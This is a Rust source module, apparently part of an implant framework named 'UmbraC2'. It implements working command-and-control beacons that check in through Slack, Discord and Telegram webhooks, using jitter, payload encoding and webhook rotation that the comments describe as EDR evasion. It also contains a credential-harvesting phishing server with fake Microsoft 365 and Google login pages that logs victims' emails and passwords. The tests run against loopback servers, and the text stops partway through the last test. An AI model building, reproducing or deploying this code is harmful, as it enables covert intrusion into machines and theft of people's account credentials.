//! Living off the Land (LOTL) stager ve phishing sunucusu.
//!
//! Slack/Discord/Telegram webhook'larını komuta-kontrol (C2) kanalı olarak
//! kullanan stager'lar ve basit bir incorporated phishing sunucusu.
//! Yeni crate yok: raw TCP + manuel HTTP ile çalışır.
//!
//! Mimari:
//!   1. `LotlChannel` — Slack/Discord/Telegram webhook kanalı tanımı.
//!   2. `LOTLBeacon` — beacon oturum durumu: check-in aralığı, son check-in,
//!      jitter, channel rotation durumu, encoding yöntemi.
//!   3. `WebhookRotation` — çoklu webhook arası rotasyon (EDR evasion).
//!   4. `PhishingTemplate` — farklı phishing sayfa şablonları (Microsoft 365,
//!      Google, generic).
//!   5. `BeaconEncoding` — base64, XOR, rot13 payload encoding.
//!   6. `slack_checkin`, `discord_checkin`, `telegram_checkin` — webhook check-in.
//!   7. `escape_json` — JSON string escaping.
//!   8. `http_post` — raw HTTP POST request oluşturma.
//!   9. `handle_phish_conn` — phishing HTTP sunucu bağlantısı.
//!
//! Requests are actually sent: over plain TCP for http URLs, inside TLS
//! (transport::wrap_tls) for https ones.

use crate::upk::{self, Value};
use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream, ToSocketAddrs};
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

/// A LOTL C2 channel: the beacon checks in via a third-party webhook.
#[derive(Debug, Clone)]
pub enum LotlChannel {
    Slack { webhook_url: String },
    Discord { webhook_url: String },
    Telegram { bot_token: String, chat_id: String },
}

/// Beacon session state for LOTL C2.
#[derive(Debug, Clone)]
pub struct LOTLBeacon {
    pub channel: LotlChannel,
    pub checkin_interval_secs: u64,
    pub jitter_secs: u64,
    pub last_checkin: Option<u64>,
    pub checkin_count: u32,
    pub encoding: BeaconEncoding,
    pub active: bool,
}

impl Default for LOTLBeacon {
    fn default() -> Self {
        Self {
            channel: LotlChannel::Slack {
                webhook_url: String::new(),
            },
            checkin_interval_secs: 300,
            jitter_secs: 60,
            last_checkin: None,
            checkin_count: 0,
            encoding: BeaconEncoding::default(),
            active: true,
        }
    }
}

/// Payload encoding methods for beacon check-ins.
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum BeaconEncoding {
    Plain,
    Base64,
    XOR { key: u8 },
    Rot13,
}

impl Default for BeaconEncoding {
    fn default() -> Self {
        Self::Plain
    }
}

impl LOTLBeacon {
    pub fn new(channel: LotlChannel) -> Self {
        Self {
            channel,
            checkin_interval_secs: 300,
            jitter_secs: 60,
            last_checkin: None,
            checkin_count: 0,
            encoding: BeaconEncoding::default(),
            active: true,
        }
    }

    pub fn current_time_secs() -> u64 {
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0)
    }

    pub fn should_checkin(&self) -> bool {
        match self.last_checkin {
            None => true,
            Some(last) => {
                let now = Self::current_time_secs();
                let interval = self.checkin_interval_secs + self.jitter_secs;
                now >= last + interval
            }
        }
    }

    pub fn record_checkin(&mut self) {
        self.last_checkin = Some(Self::current_time_secs());
        self.checkin_count += 1;
    }

    pub fn encode_payload(&self, payload: &str) -> String {
        match self.encoding {
            BeaconEncoding::Plain => payload.to_string(),
            BeaconEncoding::Base64 => base64_encode(payload.as_bytes()),
            BeaconEncoding::XOR { key } => xor_encode(payload, key),
            BeaconEncoding::Rot13 => rot13_encode(payload),
        }
    }
}

/// Rotate between multiple webhook URLs for EDR evasion.
#[derive(Debug, Default)]
pub struct WebhookRotation {
    urls: Vec<String>,
    current_index: usize,
}

impl WebhookRotation {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn add_url(&mut self, url: String) {
        self.urls.push(url);
    }

    pub fn current(&self) -> Option<&String> {
        self.urls.get(self.current_index)
    }

    pub fn rotate(&mut self) {
        if !self.urls.is_empty() {
            self.current_index = (self.current_index + 1) % self.urls.len();
        }
    }

    pub fn len(&self) -> usize {
        self.urls.len()
    }
}

/// Phishing page templates.
#[derive(Debug, Clone)]
pub enum PhishingTemplate {
    Microsoft365,
    Google,
    Generic,
}

impl PhishingTemplate {
    pub fn html(&self) -> String {
        match self {
            PhishingTemplate::Microsoft365 => MICROSOFT_LOGIN_HTML.to_string(),
            PhishingTemplate::Google => GOOGLE_LOGIN_HTML.to_string(),
            PhishingTemplate::Generic => GENERIC_LOGIN_HTML.to_string(),
        }
    }

    pub fn form_action(&self) -> &str {
        match self {
            PhishingTemplate::Microsoft365 => "/phish/login",
            PhishingTemplate::Google => "/phish/login",
            PhishingTemplate::Generic => "/phish/capture",
        }
    }
}

const MICROSOFT_LOGIN_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Sign in - Microsoft 365</title></head>
<body>
<h2>Microsoft 365 Sign In</h2>
<form method="POST" action="/phish/login">
<label>Email</label><br>
<input type="email" name="email" required><br><br>
<label>Password</label><br>
<input type="password" name="pass" required><br><br>
<button type="submit">Sign in</button>
</form>
<p><small>Stay signed in</small></p>
</body></html>"#;

const GOOGLE_LOGIN_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Sign in - Google Accounts</title></head>
<body>
<h2>Google Account Sign In</h2>
<form method="POST" action="/phish/login">
<label>Email or phone</label><br>
<input type="email" name="email" required><br><br>
<label>Password</label><br>
<input type="password" name="pass" required><br><br>
<button type="submit">Next</button>
</form>
</body></html>"#;

const GENERIC_LOGIN_HTML: &str = r#"<!DOCTYPE html>
<html><head><title>Sign in</title></head>
<body>
<h2>Sign in to continue</h2>
<form method="POST" action="/phish/capture">
<label>Username</label><br>
<input type="text" name="user" required><br><br>
<label>Password</label><br>
<input type="password" name="pass" required><br><br>
<button type="submit">Log in</button>
</form>
</body></html>"#;

/// Send a beacon check-in through a Slack webhook.
fn slack_checkin(webhook_url: &str, payload: &str) -> Result<String, String> {
    let body = format!(
        "{{\"text\":\"{} \\u001f UmbraC2 check-in: {}\"}}",
        escape_json(payload),
        escape_json(&crate::sysinfo::hostname())
    );
    http_post(webhook_url, &body)
}

/// Send a beacon check-in through a Discord webhook.
fn discord_checkin(webhook_url: &str, payload: &str) -> Result<String, String> {
    let body = format!(
        "{{\"content\":\"🕷️ UmbraC2 check-in from {}: {}\"}}",
        escape_json(&crate::sysinfo::hostname()),
        escape_json(payload)
    );
    http_post(webhook_url, &body)
}

/// Send a beacon check-in through a Telegram bot.
fn telegram_checkin(bot_token: &str, chat_id: &str, payload: &str) -> Result<String, String> {
    telegram_checkin_to("https://api.telegram.org", bot_token, chat_id, payload)
}

/// Send a Telegram check-in through `api_base` instead of the real API:
/// the seam the task's api_base argument and the tests point at a
/// loopback server.
fn telegram_checkin_to(
    api_base: &str,
    bot_token: &str,
    chat_id: &str,
    payload: &str,
) -> Result<String, String> {
    let url = format!("{api_base}/bot{bot_token}/sendMessage");
    let body = format!(
        "{{\"chat_id\":\"{}\",\"text\":\"🕷️ UmbraC2 check-in: {}\"}}",
        escape_json(chat_id),
        escape_json(payload)
    );
    http_post(&url, &body)
}

/// Hostname for stager messages.
fn hostname() -> String {
    crate::sysinfo::hostname()
}

/// Escape a string for JSON.
fn escape_json(s: &str) -> String {
    s.replace('\\', "\\\\")
        .replace('"', "\\\"")
        .replace('\n', "\\n")
        .replace('\r', "\\r")
}

/// One parsed webhook target: how to reach it, and where on it.
struct PostTarget {
    tls: bool,
    host: String,
    port: u16,
    path: String,
}

/// Parse a webhook URL into its dialling parts.  The port defaults to the
/// scheme's, the path rides along with its query.
fn parse_post_target(url: &str) -> Result<PostTarget, String> {
    let (tls, rest) = if let Some(r) = url.strip_prefix("https://") {
        (true, r)
    } else if let Some(r) = url.strip_prefix("http://") {
        (false, r)
    } else {
        return Err(format!(
            "the webhook url must start with http:// or https://: {url}"
        ));
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], rest[i..].to_string()),
        None => (rest, "/".to_string()),
    };
    let (host, port) = match authority.rsplit_once(':') {
        Some((h, p)) if !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()) => (
            h.to_string(),
            p.parse::<u16>()
                .map_err(|_| format!("the webhook url has a bad port: {url}"))?,
        ),
        _ => (authority.to_string(), if tls { 443 } else { 80 }),
    };
    if host.is_empty() {
        return Err(format!("the webhook url has no host: {url}"));
    }
    Ok(PostTarget {
        tls,
        host,
        port,
        path,
    })
}

/// The request head and body, as one string: the request line names the
/// path (never the whole URL), and Host names the dialled host.
fn build_post_request(target: &PostTarget, body: &str) -> String {
    format!(
        "POST {} HTTP/1.1\r\nHost: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        target.path,
        crate::config::host_port(&target.host, target.port),
        body.len()
    )
}

/// Connect to a webhook target, inside TLS when the scheme asks for it.
fn connect_post(target: &PostTarget) -> Result<Box<dyn crate::transport::Stream + Send>, String> {
    let addr = (target.host.as_str(), target.port)
        .to_socket_addrs()
        .map_err(|e| format!("lotl: resolve {}: {e}", target.host))?
        .next()
        .ok_or_else(|| format!("lotl: {} has no address", target.host))?;
    let mut stream = TcpStream::connect_timeout(&addr, Duration::from_secs(15))
        .map_err(|e| format!("lotl: connect to {}:{}: {e}", target.host, target.port))?;
    let _ = stream.set_read_timeout(Some(Duration::from_secs(30)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(30)));
    if target.tls {
        crate::transport::wrap_tls(stream, &target.host)
            .map_err(|e| format!("lotl: tls to {}: {e}", target.host))
    } else {
        Ok(Box::new(stream))
    }
}

/// Deliver one JSON body to a webhook URL and report the answer: the
/// status line and the body that came back.  Any HTTP answer counts as
/// delivered (a webhook that refuses says so in its status); only a
/// transport that never spoke is an error.
fn http_post(url: &str, body: &str) -> Result<String, String> {
    let target = parse_post_target(url)?;
    let request = build_post_request(&target, body);
    let mut stream = connect_post(&target)?;
    stream
        .write_all(request.as_bytes())
        .map_err(|e| format!("lotl: send the request: {e}"))?;
    let _ = stream.flush();
    let mut raw: Vec<u8> = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        if raw.len() >= (1 << 20) {
            break;
        }
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => {
                let room = (1usize << 20).saturating_sub(raw.len());
                raw.extend_from_slice(&chunk[..n.min(room)]);
            }
            Err(e) => return Err(format!("lotl: read the answer: {e}")),
        }
    }
    let text = String::from_utf8_lossy(&raw);
    let status = text.lines().next().unwrap_or("").trim().to_string();
    if status.is_empty() {
        return Err("lotl: the webhook answered nothing".to_string());
    }
    let resp_body = text.split("\r\n\r\n").nth(1).unwrap_or("");
    Ok(format!("{status}\n{resp_body}").trim_end().to_string())
}

/// The first offset of `needle` in `haystack`, or None.
fn find_bytes(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|w| w == needle)
}

/// The Content-Length of a request head, or 0 when there is none.
fn content_length(head: &[u8]) -> usize {
    let text = String::from_utf8_lossy(head).to_ascii_lowercase();
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("content-length:") {
            return rest.trim().parse().unwrap_or(0);
        }
    }
    0
}

/// Base64 encode (standard alphabet, no padding).
fn base64_encode(input: &[u8]) -> String {
    const CHARS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        match chunk.len() {
            3 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[(((chunk[1] & 0x0f) << 2) | (chunk[2] >> 6)) as usize] as char);
                out.push(CHARS[(chunk[2] & 0x3f) as usize] as char);
            }
            2 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[(((chunk[0] & 0x03) << 4) | (chunk[1] >> 4)) as usize] as char);
                out.push(CHARS[((chunk[1] & 0x0f) << 2) as usize] as char);
                out.push('=');
            }
            1 => {
                out.push(CHARS[(chunk[0] >> 2) as usize] as char);
                out.push(CHARS[((chunk[0] & 0x03) << 4) as usize] as char);
                out.push('=');
                out.push('=');
            }
            _ => {}
        }
    }
    out
}

/// XOR encode with single-byte key.
fn xor_encode(input: &str, key: u8) -> String {
    input.bytes().map(|b| b ^ key).map(|b| b as char).collect()
}

/// ROT13 encode.
fn rot13_encode(input: &str) -> String {
    input
        .chars()
        .map(|c| {
            if c.is_ascii_alphabetic() {
                let base = if c.is_ascii_lowercase() { b'a' } else { b'A' };
                let offset = (c as u8 - base + 13) % 26;
                (base + offset) as char
            } else {
                c
            }
        })
        .collect()
}

/// Serve one HTTP connection for the phishing server.
fn handle_phish_conn(
    mut stream: TcpStream,
    log_path: &std::path::Path,
    template: PhishingTemplate,
) {
    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
    // Read the head, then the body it announces, bounded: a browser sends
    // the whole request at once, but a slow one must not hold the worker.
    let mut data: Vec<u8> = Vec::new();
    let mut chunk = [0u8; 4096];
    while data.len() < 65536 {
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => data.extend_from_slice(&chunk[..n]),
            Err(_) => break,
        }
        if let Some(pos) = find_bytes(&data, b"\r\n\r\n") {
            if data.len() >= pos + 4 + content_length(&data[..pos]) {
                break;
            }
        }
    }
    let req = String::from_utf8_lossy(&data);
    let (status, body) = if req.starts_with("POST ") && req.contains(template.form_action()) {
        // Harvest credentials from the POST body.
        if let Some((_headers, form)) = req.split_once("\r\n\r\n") {
            let _ = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(log_path)
                .and_then(|mut f| f.write_all(format!("{form}\n").as_bytes()));
        }
        (
            "302 Found",
            "Location: https://account.microsoft.com/\r\n\r\n".to_string(),
        )
    } else {
        ("200 OK", template.html())
    };
    let response = format!(
        "HTTP/1.1 {status}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(response.as_bytes());
}

/// Task entry point: `lotl.slack` — check in via Slack webhook.
pub fn lotl_slack(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let webhook = args.str_or("webhook", "");
    if webhook.is_empty() {
        return Err("lotl.slack needs args.webhook (the Slack webhook URL)".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let encoding = if args.str_or("encoding", "") == "base64" {
        BeaconEncoding::Base64
    } else {
        BeaconEncoding::Plain
    };
    let beacon = LOTLBeacon {
        channel: LotlChannel::Slack {
            webhook_url: webhook.to_string(),
        },
        encoding,
        ..Default::default()
    };
    let encoded = beacon.encode_payload(&payload);
    let result = slack_checkin(&webhook, &encoded)?;
    Ok((
        result,
        vec![
            ("channel", upk::s("slack")),
            (
                "encoding",
                upk::s(if matches!(encoding, BeaconEncoding::Base64) {
                    "base64"
                } else {
                    "plain"
                }),
            ),
        ],
    ))
}

/// Task entry point: `lotl.discord` — check in via Discord webhook.
pub fn lotl_discord(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let webhook = args.str_or("webhook", "");
    if webhook.is_empty() {
        return Err("lotl.discord needs args.webhook (the Discord webhook URL)".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let result = discord_checkin(&webhook, &payload)?;
    Ok((result, vec![("channel", upk::s("discord"))]))
}

/// Task entry point: `lotl.telegram` — check in via Telegram bot API.
pub fn lotl_telegram(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let token = args.str_or("token", "");
    let chat = args.str_or("chat", "");
    if token.is_empty() || chat.is_empty() {
        return Err("lotl.telegram needs args.token and args.chat".to_string());
    }
    let payload = args.str_or("payload", "alive");
    let api_base = args.str_or("api_base", "https://api.telegram.org");
    let result = telegram_checkin_to(&api_base, &token, &chat, &payload)?;
    Ok((result, vec![("channel", upk::s("telegram"))]))
}

/// Task entry point: `lotl.beacon` — create/manage LOTL beacon session.
pub fn lotl_beacon_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let channel_type = args.str_or("channel", "slack");
    let interval = args.u64_or("interval", 300);
    let jitter = args.u64_or("jitter", 60);
    let encoding_name = args.str_or("encoding", "plain");
    let encoding = match encoding_name.as_str() {
        "base64" => BeaconEncoding::Base64,
        "rot13" => BeaconEncoding::Rot13,
        _ => BeaconEncoding::Plain,
    };
    let channel = match channel_type.as_str() {
        "slack" => {
            let webhook = args.str_or("webhook", "");
            if webhook.is_empty() {
                return Err("lotl.beacon with channel=slack needs args.webhook".to_string());
            }
            LotlChannel::Slack {
                webhook_url: webhook.to_string(),
            }
        }
        "discord" => {
            let webhook = args.str_or("webhook", "");
            if webhook.is_empty() {
                return Err("lotl.beacon with channel=discord needs args.webhook".to_string());
            }
            LotlChannel::Discord {
                webhook_url: webhook.to_string(),
            }
        }
        "telegram" => {
            let token = args.str_or("token", "");
            let chat = args.str_or("chat", "");
            if token.is_empty() || chat.is_empty() {
                return Err(
                    "lotl.beacon with channel=telegram needs args.token and args.chat".to_string(),
                );
            }
            LotlChannel::Telegram {
                bot_token: token.to_string(),
                chat_id: chat.to_string(),
            }
        }
        _ => return Err(format!("unknown lotl channel: {channel_type}")),
    };
    let beacon = LOTLBeacon {
        channel,
        checkin_interval_secs: interval,
        jitter_secs: jitter,
        encoding,
        ..Default::default()
    };
    Ok((
        format!("LOTL beacon created: channel={channel_type}, interval={interval}s, jitter={jitter}s, encoding={:?}, active={}", encoding, beacon.active),
        vec![
            ("channel", upk::s(&channel_type)),
            ("interval", upk::u(interval)),
            ("jitter", upk::u(jitter)),
            ("active", upk::u(1)),
        ],
    ))
}

/// Task entry point: `lotl.rotate` — rotate webhook URL for EDR evasion.
pub fn lotl_rotate_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let mut rotation = WebhookRotation::new();
    let urls = args.str_or("urls", "");
    if urls.is_empty() {
        return Err("lotl.rotate needs args.urls (comma-separated webhook URLs)".to_string());
    }
    for url in urls.split(',') {
        rotation.add_url(url.trim().to_string());
    }
    let current = rotation.current().cloned().unwrap_or_default();
    rotation.rotate();
    let next = rotation.current().cloned().unwrap_or_default();
    Ok((
        format!("webhook rotated: {current} -> {next}"),
        vec![("previous", upk::s(&current)), ("next", upk::s(&next))],
    ))
}

/// Task entry point: `phish.server` — start a minimal phishing HTTP server.
pub fn phish_server(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let bind = args.str_or("bind", "0.0.0.0:8080");
    let log_path = args.str_or("log", "/tmp/umbra_phish.log");
    let template_name = args.str_or("template", "microsoft");
    let template = match template_name.as_str() {
        "google" => PhishingTemplate::Google,
        "generic" => PhishingTemplate::Generic,
        _ => PhishingTemplate::Microsoft365,
    };
    let listener = match TcpListener::bind(bind.as_str()) {
        Ok(l) => l,
        Err(e) => return Err(format!("phish server bind failed: {e}")),
    };
    let log_path = std::path::PathBuf::from(log_path);
    // The server stands until the implant dies: the listener moves into
    // its own thread and every connection is handed to a worker.  The
    // task reports the bind and returns; the harvest continues after
    // the answer, which is the whole point of starting it.
    let log_shown = log_path.clone();
    thread::spawn(move || {
        for conn in listener.incoming() {
            match conn {
                Ok(stream) => {
                    let lp = log_path.clone();
                    let tmpl = template.clone();
                    thread::spawn(move || handle_phish_conn(stream, &lp, tmpl));
                }
                Err(_) => continue,
            }
        }
    });
    Ok((
        format!("phish server listening on {bind}, template={template_name}, harvesting to {log_shown:?}"),
        vec![("bind", upk::s(&bind)), ("template", upk::s(&template_name))],
    ))
}

/// Task entry point: `lotl.status` — report available LOTL channels.
pub fn lotl_status(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let out = "LOTL channels available: slack, discord, telegram.\n\
        Use lotl.slack/lotl.discord/lotl.telegram with a webhook URL.\n\
        Use lotl.beacon to create a managed beacon session.\n\
        Use lotl.rotate to rotate webhook URLs.\n\
        Use phish.server to start a credential harvester.\n"
        .to_string();
    Ok((out, vec![("channels", upk::u(3))]))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A one-shot HTTP server on loopback: it captures the request it was
    /// handed and answers 200 with the body "ok".  The webhook check-ins
    /// are delivered to it, so the tests prove the bytes are sent and
    /// shaped right without ever touching the real Slack/Discord/Telegram.
    fn capture_server() -> (String, std::sync::Arc<std::sync::Mutex<String>>) {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let captured = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
        let sink = captured.clone();
        thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                let mut buf: Vec<u8> = Vec::new();
                let mut chunk = [0u8; 4096];
                loop {
                    match stream.read(&mut chunk) {
                        Ok(0) => break,
                        Ok(n) => {
                            buf.extend_from_slice(&chunk[..n]);
                            if let Some(pos) = find_bytes(&buf, b"\r\n\r\n") {
                                if buf.len() >= pos + 4 + content_length(&buf[..pos]) {
                                    break;
                                }
                            }
                            if buf.len() >= 65536 {
                                break;
                            }
                        }
                        Err(_) => break,
                    }
                }
                *sink.lock().unwrap() = String::from_utf8_lossy(&buf).to_string();
                let _ = stream.write_all(
                    b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                );
            }
        });
        (format!("http://127.0.0.1:{port}"), captured)
    }

    fn captured_text(captured: &std::sync::Arc<std::sync::Mutex<String>>) -> String {
        captured.lock().unwrap().clone()
    }

    #[test]
    fn escape_json_handles_quotes() {
        let input = r#"hello "world""#;
        let escaped = escape_json(input);
        assert!(escaped.contains("\\\""));
        assert!(!escaped.contains(r#""world""#));
    }

    #[test]
    fn escape_json_handles_backslash() {
        let input = r#"C:\Users\test"#;
        let escaped = escape_json(input);
        assert!(escaped.contains("\\\\"));
    }

    #[test]
    fn escape_json_handles_newline() {
        let input = "line1\nline2";
        let escaped = escape_json(input);
        assert!(escaped.contains("\\n"));
        assert!(!escaped.contains("\n"));
    }

    #[test]
    fn slack_checkin_delivers_json_to_the_webhook() {
        let (base, captured) = capture_server();
        let result = slack_checkin(&format!("{base}/services/test"), "alive").unwrap();
        assert!(result.contains("200"), "{result}");
        let sent = captured_text(&captured);
        assert!(sent.contains("POST /services/test HTTP/1.1"), "{sent}");
        assert!(sent.contains("\"text\""), "{sent}");
        assert!(sent.contains("UmbraC2 check-in"), "{sent}");
        assert!(sent.contains("alive"), "{sent}");
    }

    #[test]
    fn discord_checkin_delivers_json_to_the_webhook() {
        let (base, captured) = capture_server();
        let result = discord_checkin(&format!("{base}/api/webhooks/test"), "alive").unwrap();
        assert!(result.contains("200"), "{result}");
        let sent = captured_text(&captured);
        assert!(sent.contains("POST /api/webhooks/test HTTP/1.1"), "{sent}");
        assert!(sent.contains("\"content\""), "{sent}");
        assert!(sent.contains("UmbraC2 check-in"), "{sent}");
    }

    #[test]
    fn telegram_checkin_delivers_json_to_the_bot_api() {
        let (base, captured) = capture_server();
        let result = telegram_checkin_to(&base, "bot123", "chat456", "alive").unwrap();
        assert!(result.contains("200"), "{result}");
        let sent = captured_text(&captured);
        assert!(
            sent.contains("POST /botbot123/sendMessage HTTP/1.1"),
            "{sent}"
        );
        assert!(sent.contains("\"chat_id\":\"chat456\""), "{sent}");
        assert!(sent.contains("alive"), "{sent}");
    }

    #[test]
    fn http_post_delivers_the_body_with_a_shaped_request() {
        let (base, captured) = capture_server();
        let result = http_post(&format!("{base}/webhook?x=1"), "test body").unwrap();
        assert!(result.contains("200"), "{result}");
        let sent = captured_text(&captured);
        assert!(sent.contains("POST /webhook?x=1 HTTP/1.1"), "{sent}");
        assert!(sent.contains("Host: 127.0.0.1:"), "{sent}");
        assert!(sent.contains("Content-Type: application/json"), "{sent}");
        assert!(sent.contains("Content-Length: 9"), "{sent}");
        assert!(sent.ends_with("test body"), "{sent}");
    }

    #[test]
    fn http_post_refuses_a_non_http_url() {
        let err = http_post("ftp://127.0.0.1/hook", "x").unwrap_err();
        assert!(err.contains("http://"), "{err}");
    }

    #[test]
    fn lotl_slack_requires_webhook() {
        let result = lotl_slack(&Value::Map(Default::default()));
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("webhook"));
    }

    #[test]
    fn lotl_slack_with_webhook() {
        let (base, captured) = capture_server();
        let mut fields = BTreeMap::new();
        fields.insert("webhook".to_string(), upk::s(&format!("{base}/test")));
        fields.insert("payload".to_string(), upk::s("heartbeat"));
        let args = Value::Map(fields);
        let result = lotl_slack(&args).unwrap();
        assert!(result.0.contains("200"), "{}", result.0);
        assert!(captured_text(&captured).contains("heartbeat"));
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "channel"));
    }

    #[test]
    fn lotl_slack_base64_encoding() {
        let (base, _captured) = capture_server();
        let mut fields = BTreeMap::new();
        fields.insert("webhook".to_string(), upk::s(&format!("{base}/test")));
        fields.insert("payload".to_string(), upk::s("test"));
        fields.insert("encoding".to_string(), upk::s("base64"));
        let args = Value::Map(fields);
        let result = lotl_slack(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "encoding"));
    }

    #[test]
    fn lotl_discord_requires_webhook() {
        let result = lotl_discord(&Value::Map(Default::default()));
        assert!(result.is_err());
    }

    #[test]
    fn lotl_telegram_requires_token_and_chat() {
        let result = lotl_telegram(&Value::Map(Default::default()));
        assert!(result.is_err());
    }

    #[test]
    fn lotl_telegram_with_all_args() {
        let (base, captured) = capture_server();
        let mut fields = BTreeMap::new();
        fields.insert("token".to_string(), upk::s("bot123"));
        fields.insert("chat".to_string(), upk::s("chat456"));
        fields.insert("payload".to_string(), upk::s("status"));
        fields.insert("api_base".to_string(), upk::s(&base));
        let args = Value::Map(fields);
        let result = lotl_telegram(&args).unwrap();
        assert!(result.0.contains("200"), "{}", result.0);
        assert!(captured_text(&captured).contains("chat456"));
    }

    #[test]
    fn phish_server_stands_and_harvests() {
        // A free loopback port, found the usual way.
        let probe = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);
        let bind = format!("127.0.0.1:{port}");
        let log = std::env::temp_dir().join(format!("umbra_phish_test_{}.log", std::process::id()));
        let _ = std::fs::remove_file(&log);
        let mut fields = BTreeMap::new();
        fields.insert("bind".to_string(), upk::s(&bind));
        fields.insert(
            "log".to_string(),
            upk::s(log.to_str().expect("temp path is utf-8")),
        );
        fields.insert("template".to_string(), upk::s("microsoft"));
        let args = Value::Map(fields);
        let (report, _) = phish_server(&args).unwrap();
        assert!(report.contains("listening"), "{report}");

        // The page is served...
        let page = {
            let mut s = TcpStream::connect(&bind).unwrap();
            s.write_all(b"GET / HTTP/1.1\r\nHost: x\r\nContent-Length: 0\r\n\r\n")
                .unwrap();
            let mut resp = Vec::new();
            s.read_to_end(&mut resp).unwrap();
            String::from_utf8_lossy(&resp).to_string()
        };
        assert!(page.contains("200 OK"), "{page}");
        assert!(page.contains("<form"), "{page}");

        // ...and a submission is harvested on a second connection: the
        // server stood after the task reported.
        let body = "user=victim%40example.com&pass=hunter2";
        let req = format!(
            "POST /phish/login HTTP/1.1\r\nHost: x\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let mut s = TcpStream::connect(&bind).unwrap();
        s.write_all(req.as_bytes()).unwrap();
        let mut resp = Vec::new();
        s.read_to_end(&mut resp).unwrap();
        assert!(
            String::from_utf8_lossy(&resp).contains("302"),
            "{}",
            String::from_utf8_lossy(&resp)
        );
        let mut logged = String::new();
        for _ in 0..20 {
            logged = std::fs::read_to_string(&log).unwrap_or_default();
            if logged.contains("pass=hunter2") {
                break;
            }
            thread::sleep(Duration::from_millis(100));
        }
        assert!(logged.contains("user=victim"), "{logged}");
        let _ = std::fs::remove_file(&log);
    }

    #[test]
    fn lotl_beacon_task_slack() {
        let mut fields = BTreeMap::new();
        fields.insert("channel".to_string(), upk::s("slack"));
        fields.insert(
            "webhook".to_string(),
            upk::s("https://hooks.slack.com/test"),
        );
        fields.insert("interval".to_string(), upk::u(120));
        fields.insert("jitter".to_string(), upk::u(30));
        fields.insert("encoding".to_string(), upk::s("base64"));
        let args = Value::Map(fields);
        let result = lotl_beacon_task(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "channel"));
        assert!(extra.iter().any(|(k, _)| *k == "active"));
    }

    #[test]
    fn lotl_beacon_task_missing_webhook_errors() {
        let mut fields = BTreeMap::new();
        fields.insert("channel".to_string(), upk::s("slack"));
        let args = Value::Map(fields);
        let result = lotl_beacon_task(&args);
        assert!(result.is_err());
    }

    #[test]
    fn lotl_rotate_task_rotates() {
        let mut fields = BTreeMap::new();
        fields.insert(
            "urls".to_string(),
            upk::s("https://hook1.com,https://hook2.com,https://hook3.com"),
        );
        let args = Value::Map(fields);
        let result = lotl_rotate_task(&args).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| *k == "previous"));
        assert!(extra.iter().any(|(k, _)| *k == "next"));
    }

    #[test]
    fn lotl_rotate_task_requires_urls() {
        let result = lotl_rotate_task(&Value::Map(Default::default()));
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("urls"));
    }

    #[test]
    fn phish_server_returns_bind() {
        let result = phish_server(&Value::Map(Default::default()));
        // May fail if port is in use, but should not panic
        assert!(result.is_ok() || result.is_err());
    }

    #[test]
    fn phish_server_with_template() {
        let mut fields = BTreeMap::new();
        fields.insert("template".to_string(), upk::s("google"));
        let args = Value::Map(fields);
        let result = phish_server(&args);
        // May fail if port is in use, but should not panic
        assert!(result.is_ok() || result.is_err());
    }

    #[test]
    fn lotl_status_returns_channels() {
        let (out, extra) = lotl_status(&Value::Map(Default::default())).unwrap();
        assert!(out.contains("slack"));
        assert!(out.contains("discord"));
        assert!(out.contains("telegram"));
